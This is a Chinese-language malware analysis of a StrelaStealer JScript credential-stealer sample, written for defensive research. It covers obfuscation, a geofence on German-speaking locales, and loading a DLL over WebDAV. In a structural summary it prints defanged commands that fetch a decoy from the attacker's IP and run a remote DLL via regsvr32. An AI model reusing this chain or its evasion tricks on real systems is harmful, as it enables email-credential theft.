# [sample] Windows_202611_StrelaStealer_ArrayCodepoint_ThisConcat_JS_fe0ad06e（2026-11-12 StrelaStealer 邮箱凭据窃密 JS：this 动态拼装、德语区地理围栏与 WebDAV 无文件加载实样）

* **攻击类型**：其他用户行为诱骗 · 德语区定向假发票 JS 投递、局部地理围栏校验与 WebDAV 远程 DLL 注册（Initial Access / Execution / Defense Evasion）
* **活跃时间与地区**：2026-11-12 首次捕获（MalwareBazaar 归档，标签 `js, StrelaStealer`） · 定向针对德语区（DACH：德国、奥地利、瑞士、列支敦士登、卢森堡）Windows 桌面环境（内嵌系统 Locale 白名单校验）；具体发案数、感染量与涉案金额未披露
* **涉事软件与样本**：原始交付文件名 `1069213721858624703.js`（纯文本 JScript，体积 `25,700` 字节，`2` 行） · 恶意家族标注 `StrelaStealer` / `StrelaStealer-JS` · 前台假发票诱饵端点与落地文件（已去活）：`hxxp://193[.]143[.]1[.]205/invoice[.]php` -> `%temp%\invoice.pdf` · 远端 WebDAV 共享与载荷（已去活）：`\\193[.]143[.]1[.]205@8888\davwwwroot\154733224327[.]dll` · 样本 SHA-256：`fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8`（加密归档 ZIP SHA-256：`6924bee0bc32faecdf881db9463832cf248b8ef54a7b2f30aeb0d89e89a8c06e`，体积 `4,834` 字节） · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/StrelaStealer-JS_fe0ad06eb394_fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/StrelaStealer-JS_fe0ad06eb394fc17.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：纯数字命名脚本投递与 `this[拼接]` 无字面量混淆

* **行为序列与强迫交互**：
  1. 依据原档案记录，攻击者以假发票主题投递纯数字命名的 `.js` 附件（`1069213721858624703.js`，`25,700` 字节），诱导收件人双击通过 `wscript.exe` 运行。
  2. 脚本入口函数 `xsyvov()` 全文不出现 `eval`、`WScript`、`powershell` 或 `regsvr32` 字面量，而是在文件末尾对 `60` 个随机变量反复重新赋值为单字符或引号，再通过 `this[变量拼接]` 动态索引全局对象与求值器；脚本本体不含登录窗体或假密码输入框。
* **真实诱骗原话 / 界面文案**：原文未披露前置邮件诱导话术（本地 `.js` 为命令行脚本加载器，不含 UI 提示语）。

#### 阶段 2：德语区 Windows Locale 地理围栏校验

* **行为序列与强迫交互**：
  1. 动态求值启动后，脚本实例化 `WScript.Shell` 并读取注册表键 `HKEY_CURRENT_USER\Control Panel\International\Locale` 获取当前系统区域十六进制码。
  2. 将十六进制 Locale 值经 `parseInt(..., 8+8)` 解析并加上偏移常数 `3671`，依次比对硬编码数值数组 `[4702, 6750, 8798, 7774, 5726, 6743]`（对应德语区 LCID：`0x0407` 德国、`0x0807` 瑞士、`0x0C07` 奥地利、`0x1007` 卢森堡、`0x1407` 列支敦士登及 `0x0C00`）；若非目标区域则直接静默退出以规避沙箱分析。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：前台展示远端假发票 PDF 掩护后台 WebDAV DLL 加载

* **行为序列与强迫交互**：
  1. 命中德语区环境后，`WScript.Shell.run(..., 0, 0)` 以隐藏窗口执行复合命令行：先调用 PowerShell 从 `hxxp://193[.]143[.]1[.]205/invoice[.]php` 下载诱饵文档至 `%temp%\invoice.pdf` 并用 `start` 在前台打开以稳住受害者。
  2. 与此同时，命令串经 `net use` 挂载裸 IP WebDAV 共享 `\\193[.]143[.]1[.]205@8888\davwwwroot\`（借 8888 端口传输），并调用 `regsvr32 /s` 静默加载远程 DLL `154733224327[.]dll`；依据原档案与 MalwareBazaar 归属，`StrelaStealer` 随后窃取本地 Outlook 与 Thunderbird 邮件客户端凭据（远程 DLL 本体未随单包落盘）。
* **真实诱骗原话 / 界面文案**：原文未披露远端 `invoice.pdf` 展示内容具体文案。

---

### 真实样本静态逆向与代码对抗特征

* **变量重赋值拼装与地理围栏脱敏锚点（提取自本地实样 `fe0ad06e...js`，25,700 字节）**：
  * 样本魔数 `66756e6374696f6e`（`function`），尾部变量经静态常量折叠还原后结构如下（IP 与路径已去活，仅展示非可执行结构摘要）：

```text
Entry Reflex : cdkltlrz = this; zlznrtyhu = cdkltlrz['eval']
Locale Gate  : RegRead('HKCU\Control Panel\International\Locale') -> parseInt(val, 16) + 3671
               Target Array [4702, 6750, 8798, 7774, 5726, 6743] => DE/AT/CH/LU/LI & 0x0C00
Decoy Track  : powershell Invoke-WebRequest hxxp://193[.]143[.]1[.]205/invoice[.]php -> %temp%\invoice.pdf ; start
WebDAV Track : net use \\193[.]143[.]1[.]205@8888\davwwwroot\ -> regsvr32 /s ...\154733224327[.]dll
```

* **对抗架构与防御缓解**：
  * **架构原理（执行 / 防御规避）**：结合 `this[concat]` 反射、全文件变量覆盖赋值的字符串拆分、DACH 区域码校验以及“前台下载展示真 PDF + 后台 WebDAV 无文件 `regsvr32` 执行”的双轨策略，同时绕过静态特征与非德语沙箱动态分析。
  * **防御缓解措施**：邮件与压缩包入口限制外源 `.js` 脚本执行；对存在全局 `this[拼接]` 动态反射及大量单字符变量末位重赋值的 JScript 进行静态归一化还原检测，并在终端侧阻断 `wscript.exe` 挂载外部 WebDAV 裸 IP 共享后调用 `regsvr32 /s` 的行为链。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8/](https://bazaar.abuse.ch/sample/fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8/)
  * **完整 SHA-256**：`fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8`（`25,700` 字节；加密归档 ZIP SHA-256：`6924bee0bc32faecdf881db9463832cf248b8ef54a7b2f30aeb0d89e89a8c06e`，体积 `4,834` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/StrelaStealer-JS_fe0ad06eb394_fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/StrelaStealer-JS_fe0ad06eb394fc17.js`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\fe0ad06eb394fc17\fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8.js`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\fe0ad06eb394fc17\fe0ad06eb394fc171c2989250e5769184c791b73957a0a3c295e4752774084d8.zip`
